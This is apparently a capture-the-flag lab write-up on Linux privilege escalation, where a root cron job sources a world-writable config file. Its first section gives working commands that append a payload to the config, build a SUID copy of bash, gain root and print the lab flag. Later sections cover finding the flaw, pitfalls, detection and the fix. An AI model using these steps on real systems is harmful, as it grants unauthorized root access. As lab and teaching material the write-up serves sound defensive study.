# C02 · Station B — Writable Sourced Config · ★★☆☆

> **Chapter:** [[Chapter-02-Overview]] · **Next:** [[C02-Station-C-Writable-Drop-Dir]]
> **Host:** `hollow-backup-01` (`target-cron`) · **Target:** `/etc/rtr/backup.conf` (config a root cron sources, mode `0666`)
> **The bug:** the root cron script is locked `0755`, but it `source`s a world-writable config — and `source` runs the config as shell code.

The script passes review; its input doesn't. `source` doesn't *read* a config, it **runs** it — so a writable config is a writable root command.

---

## 1. Exploit — do this first

```bash
labuser1@target-cron:~$ echo 'cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash' >> /etc/rtr/backup.conf
labuser1@target-cron:~$ sleep 65                       # root's cron runs backup-run.sh, which sources the config
labuser1@target-cron:~$ /tmp/rootbash -p
rootbash-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
rootbash-5.2# cat /root/flag.txt
R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

| Token | What it does |
|---|---|
| `>>` | **append** — keeps `SRC=`/`DEST=` intact so the backup still succeeds and nothing looks off |
| `. /etc/rtr/backup.conf` | the script's own line; `.` is bash's short name for `source`, which runs every line of the config in the root process |
| `cp … && chmod 6777` | root builds a root-owned SUID copy of bash (the Station-A primitive) |
| `/tmp/rootbash -p` | `-p` keeps `euid=0`; without it bash resets it back to 1001 |

---

## 2. How you find it

```bash
labuser1@target-cron:~$ cat /etc/cron.d/rtr-backup
* * * * * root /usr/local/sbin/backup-run.sh
labuser1@target-cron:~$ ls -la /usr/local/sbin/backup-run.sh
-rwxr-xr-x 1 root root ... /usr/local/sbin/backup-run.sh      # 0755 — you can't edit it
labuser1@target-cron:~$ cat /usr/local/sbin/backup-run.sh
#!/bin/bash
# site backup -- settings live in /etc/rtr/backup.conf
. /etc/rtr/backup.conf
/usr/bin/tar czf "${DEST:-/opt/backups/logs.tgz}" "${SRC:-/var/log}" >/dev/null 2>&1
```

A system crontab line has seven fields — `minute hour dom month dow user command`; the `root` field runs the job as root. The script is locked (`0755 root:root`), so beginners stop. Don't: the leading `.` sources a config. Check **its** perms:

```bash
labuser1@target-cron:~$ ls -la /etc/rtr/backup.conf
-rw-rw-rw- 1 root root ... /etc/rtr/backup.conf
```

Mode `0666` — root-owned, world-writable. That is the hole.

---

## 3. Why it works

`source` (`.`) is an **interpreter, not a parser** — it executes every line of the sourced file in the current (root) shell. `SRC=/var/log` and `cp /bin/bash …` are both just commands to it; bash can't tell them apart.

---

## 4. Pitfalls

- **`0755 root:root` on the script means nothing if a file it reads is writable.** Read what the script `source`s / `eval`s / redirects from before calling it "locked."
- **`>` truncates.** The `${VAR:-default}` fallbacks keep the backup working, but a diff shows the clobber. Use `>>`.
- **`printf 'cp …'` with no trailing `\n`** glues your payload onto `DEST=…` into one broken command. `echo` adds the newline.
- **Standard rootbash gotchas** — sticky `/tmp`, `-p` required — carry over from [[C02-Station-A-Writable-Cron-Script]].

---

## 5. Detect & fix

- **Detect:** grep cron-run scripts for `source` / `.`, then audit the permissions of every file they read — a world-writable file under `/etc` is almost always the bug. Recipes in [[Blue-Team-Playbook]].
- **Fix:** `chown root:root /etc/rtr/backup.conf && chmod 0644 /etc/rtr/backup.conf`; structurally, **parse** configs (`awk -F=`) instead of sourcing them so a config can only set data, never run code. More in [[Blue-Team-Playbook]].

---

## 6. What you learned

- **`source` runs code.** Every file a privileged shell sources is a privilege boundary — not for its contents, but for the mechanism that loads it. If users can write it, users run code as the sourcer.
- **The trust boundary is the whole chain, not the entry point.** "I can't edit the script" is the beginner's stop — keep going. Same family as [[C02-Station-C-Writable-Drop-Dir]] (a writable directory) and [[C02-Station-D-Cron-PATH-Hijack]] (a writable `PATH`).
- **Same universal ending as [[C02-Station-A-Writable-Cron-Script]]** — only the vehicle changes.

> Next: [[C02-Station-C-Writable-Drop-Dir]] · Related: [[C02-Station-A-Writable-Cron-Script]] · [[Blue-Team-Playbook]]
